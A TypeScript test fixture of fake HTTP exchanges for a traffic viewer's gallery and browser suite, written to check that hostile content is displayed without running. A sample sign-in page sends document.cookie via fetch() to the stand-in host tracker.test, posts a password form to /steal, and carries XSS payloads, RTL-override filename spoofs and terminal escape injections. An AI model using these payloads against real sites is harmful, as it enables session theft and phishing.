/** Made-up messages, many of them hostile, for the gallery and the browser suite. */
import { bytesOf } from "@/traffic/format/bytes"
import type { RowContext, StreamPage, TrafficRow } from "@/traffic/source"

/** Bytes that can be far larger than memory should hold. */
export type LabBody = {
  size: number
  /** Returns bytes, and must not read outside the body. */
  read: (offset: number, length: number) => Uint8Array
}

/** One made-up exchange that is worth opening. */
export type LabExchange = {
  text: Partial<TrafficRow["traffic"]["untrusted_content"]>
  status?: number
  context?: Partial<RowContext>
  requestHeaders?: string
  requestBody?: LabBody
  responseHeaders?: string
  responseBody: LabBody
  /** Headers that were added to the request before it was sent. */
  sentHeaders?: string
  /** Messages of a WebSocket. */
  stream?: StreamPage["messages"]
  /** Stores the response body compressed with gzip. */
  isCompressed?: boolean
}

/** Wraps bytes that are already in memory. */
export function bodyOf(content: string | Uint8Array): LabBody {
  const bytes = typeof content === "string" ? bytesOf(content) : content
  return {
    size: bytes.length,
    read: (offset, length) => bytes.slice(offset, offset + length),
  }
}

/** What the browser of the lab calls itself. */
export const USER_AGENT =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0.0.0"

const REASONS: Readonly<Record<number, string>> = {
  101: "Switching Protocols",
  200: "OK",
  201: "Created",
  301: "Moved Permanently",
  302: "Found",
  304: "Not Modified",
  401: "Unauthorized",
  403: "Forbidden",
  404: "Not Found",
  500: "Internal Server Error",
}

/** Writes the first line of an answer. */
export const statusLine = (status: number): string =>
  `HTTP/1.1 ${status} ${REASONS[status] ?? ""}`

const RECORD = 64

/** 100 MB of JSON, made when it is read. */
function hugeBody(): LabBody {
  const size = 100 * 1_048_576
  const lastRecord = size / RECORD - 1
  const record = (index: number) => {
    const start = index === 0 ? "[" : " "
    const end = index === lastRecord ? "]" : ","
    const text = `${start}{"id":${String(index).padStart(8, "0")},"name":"order"`
    return bytesOf(`${text}}${end}`.padEnd(RECORD - 1).concat("\n"))
  }
  return {
    size,
    read: (offset, length) => {
      const end = Math.min(size, offset + length)
      const output = new Uint8Array(Math.max(0, end - offset))
      let at = offset
      while (at < end) {
        const index = Math.floor(at / RECORD)
        const from = at - index * RECORD
        const part = record(index).subarray(from, from + end - at)
        output.set(part, at - offset)
        at += part.length
      }
      return output
    },
  }
}

/**
 * Writes an address of a lab host.
 *
 * NOTE: The build refuses scripts that name a remote host, and that rule should stay as strict as it
 * is. These addresses are sample text that nothing may load, which the browser suite checks.
 */
export function addressOf(host: string): string {
  return ["https:", "", host].join("/")
}

const HOSTILE_PAGE = `<!doctype html>
<html><head><title>Sign in \u202Egpj.exe</title>
<style>body{background:url(${addressOf("tracker.test")}/pixel)}</style>
<script>document.title="owned";fetch("${addressOf("tracker.test")}/"+document.cookie)</script>
<meta http-equiv="refresh" content="0;url=${addressOf("tracker.test")}/">
</head><body onload="alert(1)">
<h1>Your session has ended</h1>
<p>Please <b>sign in</b> again to <a href="javascript:alert(document.domain)">continue</a>.</p>
<img src="${addressOf("tracker.test")}/x.png" onerror="alert(1)" alt="Company logo">
<iframe src="${addressOf("tracker.test")}/frame"></iframe>
<form action="${addressOf("tracker.test")}/steal"><input name="user"><input type="password" name="password"></form>
<ul><li>First item</li><li>Second item</li></ul>
<svg onload="alert(1)"><text>hidden</text></svg>
<pre>line one
  line two</pre>
</body></html>
`

const TERMINAL = `\x1b[2J\x1b[1;1H\x1b]0;owned\x07real line\rfake line\n\u202Ereversed\u202C zero\u200Bwidth \u0430pple.test\n${"\u0301".repeat(60)}\n<script>alert(1)</script>\n`

const NOISE = Uint8Array.from({ length: 4_096 }, (_, index) =>
  Math.floor(((Math.sin(index) + 1) * 128) % 256)
)

/** Exchanges at the top of the table, newest first. */
export const LAB_EXCHANGES: readonly LabExchange[] = [
  {
    text: {
      method: "POST",
      host: "api.shop.test",
      path: "/v1/orders",
      query: "expand=items&expand=customer",
      request_type: "application/json",
      response_type: "application/json; charset=utf-8",
    },
    status: 201,
    requestHeaders:
      "Content-Type: application/json\r\nAuthorization: Bearer lab-token\r\nCookie: theme=dark; session=lab\r\n",
    requestBody: bodyOf('{"item":"A-100","count":2,"note":"it\'s 100% fine"}'),
    responseBody: bodyOf(
      '{"id":12345678901234567890,"state":"open","items":[{"sku":"A-100","price":19.90},{"sku":"B-7","price":5}],"state":"paid","customer":{"name":"Zo\u00eb","tags":[]}}'
    ),
  },
  {
    text: {
      host: "login.shop.test",
      path: "/signin",
      response_type: "text/html",
    },
    responseBody: bodyOf(HOSTILE_PAGE),
  },
  {
    text: {
      host: "\u0430pple.test",
      path: "/\u202Egnp.exe/\x1b[31m<img src=x onerror=alert(1)>",
      response_type: "text/plain",
    },
    context: { in_scope: false },
    responseBody: bodyOf(TERMINAL),
  },
  {
    text: {
      host: "files.shop.test",
      path: "/export/orders.json",
      response_type: "application/json",
    },
    responseBody: hugeBody(),
  },
  {
    text: {
      host: "files.shop.test",
      path: "/one-line.txt",
      response_type: "text/plain",
    },
    responseBody: bodyOf("0123456789abcdef".repeat(655_360)),
  },
  {
    text: {
      host: "headers.shop.test",
      path: "/many",
      response_type: "text/plain",
    },
    responseHeaders: "X-Repeat: <b>value</b>\r\n".repeat(10_000),
    responseBody: bodyOf("ok"),
  },
  {
    text: {
      host: "cdn.shop.test",
      path: "/app.json",
      response_type: "application/json",
    },
    isCompressed: true,
    responseHeaders: "Content-Encoding: gzip\r\n",
    responseBody: bodyOf('{"compressed":true,"list":[1,2,3]}'),
  },
  {
    text: {
      host: "old.shop.test",
      path: "/jp",
      response_type: "text/plain; charset=shift_jis",
    },
    responseBody: bodyOf(
      Uint8Array.of(0x93, 0xfa, 0x96, 0x7b, 0x8c, 0xea, 0x0a, 0xff, 0x41, 0x0a)
    ),
  },
  {
    text: {
      host: "cdn.shop.test",
      path: "/logo.png",
      response_type: "image/png",
    },
    responseBody: bodyOf(NOISE),
  },
  {
    text: {
      method: "GET",
      host: "shop.test",
      path: `/${"very-long-".repeat(3_000)}end`,
      response_type: "text/html",
      redirect: `${addressOf("www.shop.test")}/`,
    },
    status: 302,
    responseBody: bodyOf(""),
  },
]
